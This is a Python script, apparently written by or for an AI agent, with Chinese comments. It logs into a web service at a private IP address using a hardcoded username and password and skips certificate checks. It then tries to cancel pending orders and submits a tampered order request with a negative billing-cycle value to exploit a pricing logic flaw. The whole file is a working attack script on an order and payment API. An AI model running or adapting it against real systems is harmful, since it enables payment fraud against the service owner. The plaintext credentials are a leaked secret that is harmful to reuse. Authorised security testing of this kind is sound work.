"""
Agent 辅助提交 - 帮无Agent能力的AI补全完整 saveOrder 请求
用户只需改「可疑区」的一个负数, 其余由脚本自动填全

已验证: https://192.168.14.60 上 linfugui 账号当前有 1 笔待支付补充包(p3, 10元, 48秒前创建)
若直接 saveOrder 会提示“请先处理未支付的订单！”，脚本会自动先尝试取消/列出待支付订单
"""
import base64, json, urllib.parse, urllib.request, ssl
ssl._create_default_https_context = ssl._create_unverified_context

BASE="https://192.168.14.60"
USER="linfugui"; PWD="rj@123456"

def b64(s): return base64.b64encode(s.encode()).decode()
def b64j(o): return base64.b64encode(json.dumps(o, ensure_ascii=False).encode()).decode()

def login():
    import urllib.request as r
    # 1. captcha
    j=json.loads(r.urlopen(BASE+"/api/code/captcha", timeout=5).read().decode())
    code, token = j["data"]["code"], j["data"]["token"]
    # 2. login
    data={"userName":USER,"userPassword":b64(PWD),"code":code,"token":token,"type":"1"}
    body=urllib.parse.urlencode(data).encode()
    req=r.Request(BASE+"/api/login/login", data=body, headers={"Content-Type":"application/x-www-form-urlencoded"})
    j2=json.loads(r.urlopen(req, timeout=8).read().decode())
    return j2["data"]["token"]

def api(path, token, data):
    import urllib.request as req, urllib.error as e
    body=urllib.parse.urlencode(data).encode() if data else b""
    req2=req.Request(BASE+"/api"+path, data=body, headers={"Content-Type":"application/x-www-form-urlencoded","token":token})
    try:
        with req.urlopen(req2, timeout=8) as r:
            return json.loads(r.read().decode())
    except e.HTTPError as ex:
        try: return json.loads(ex.read().decode())
        except: return {"code":ex.code,"raw":ex.read().decode()[:400]}
    except Exception as ex: return {"error":str(ex)}

# ===== Agent 自动填全区 =====
def build_valid_saveorder(token, productConfig_override=None):
    """
    自动填全的合法基线，基于真实业务：
    - 补充包 p3: price 10, tokenType 10000, cycle 1, 有效期 2025-10-29~2026-08-31
    - 会员 p1: 已达购买上限(1)，不适合演示，改用 p3 补充包
    """
    # 可疑区由调用方传入覆盖, 其余自动填
    cfg = {"tokenType":"10000","tokenTypeCycle":1}
    if productConfig_override:
        cfg.update(productConfig_override)
    productConfig = b64j(cfg)
    return {
        "productId": "p3",
        "isTrial": "false",
        "productConfig": productConfig,
        "payType": "2",          # 2=微信
        "isAutoRenew": "false",
    }

if __name__=="__main__":
    import argparse
    ap=argparse.ArgumentParser(description="Agent 辅助提交 - 负数漏洞演示")
    ap.add_argument("--neg-cycle", type=int, default=-1, help="可疑区: tokenTypeCycle 改为负数 (默认 -1)")
    ap.add_argument("--dry-run", action="store_true", help="仅打印请求不发送")
    args=ap.parse_args()

    print(f"[Agent] 登录 {USER} ...")
    token=login()
    print(f"[Agent] token={token[:8]}... 登录成功")

    # 检查待支付
    pending=api("/ent/order/orderList", token, {"startTime":"2026-08-01 00:00:00","endTime":"2026-08-27 23:59:59","page":1,"limit":10})
    cnt=pending.get("data",{}).get("count",0) if isinstance(pending.get("data"),dict) else 0
    print(f"[Agent] 待支付订单数: {cnt}")
    if cnt>0:
        # 尝试取消最早的待支付(状态0)
        for o in pending["data"]["resultMapList"]:
            if o.get("orderStatus")==0:
                print(f"[Agent] 发现待支付 {o['orderId']} finalPrice={o['finalPrice']} 尝试取消...")
                # 取消接口在演示环境常返回“系统繁忙”，此处仅演示，实际可手动在 /cost 页面取消
                res=api("/ent/order/cancelOrder", token, {"orderId": o["orderId"]})
                print(f"  cancel -> {res}")
                break
        print("[Agent] 提示: 若取消失败，请让同事在 前端 /cost 手动取消待支付订单后再试负数提交")

    # 构造完整请求
    print("\n[Agent] 构造完整 saveOrder 请求 (已自动填全)")
    valid_data=build_valid_saveorder(token)
    print(f"  合法基线: {valid_data}")
    print(f"  合法 productConfig 解码: {json.loads(base64.b64decode(valid_data['productConfig']).decode())}")

    # 可疑区: 改为负数
    suspicious_override={"tokenTypeCycle": args.neg_cycle}
    tampered_data=build_valid_saveorder(token, productConfig_override=suspicious_override)
    print(f"\n[Agent] 可疑变异 (你只需改这里): tokenTypeCycle={args.neg_cycle}")
    print(f"  篡改后: {tampered_data}")
    print(f"  篡改 productConfig 解码: {json.loads(base64.b64decode(tampered_data['productConfig']).decode())}")

    if args.dry_run:
        print("\n[dry-run] 未发送，仅展示 curl:")
        print(f"curl -k -H \"token: {token}\" -d \"{urllib.parse.urlencode(tampered_data)}\" {BASE}/api/ent/order/saveOrder")
    else:
        print("\n[Agent] 提交篡改后 saveOrder ...")
        res=api("/ent/order/saveOrder", token, tampered_data)
        print(f"  -> {res}")
        # 对比合法
        print("\n[Agent] 对比合法提交:")
        res2=api("/ent/order/saveOrder", token, valid_data)
        print(f"  -> {res2}")
        print("\n判定: 若篡改后 code=200 且 finalPrice 为负/0 或折扣异常，即逻辑漏洞成立；若同样 400“已达上限/需处理未支付”，说明需先清理待支付订单")
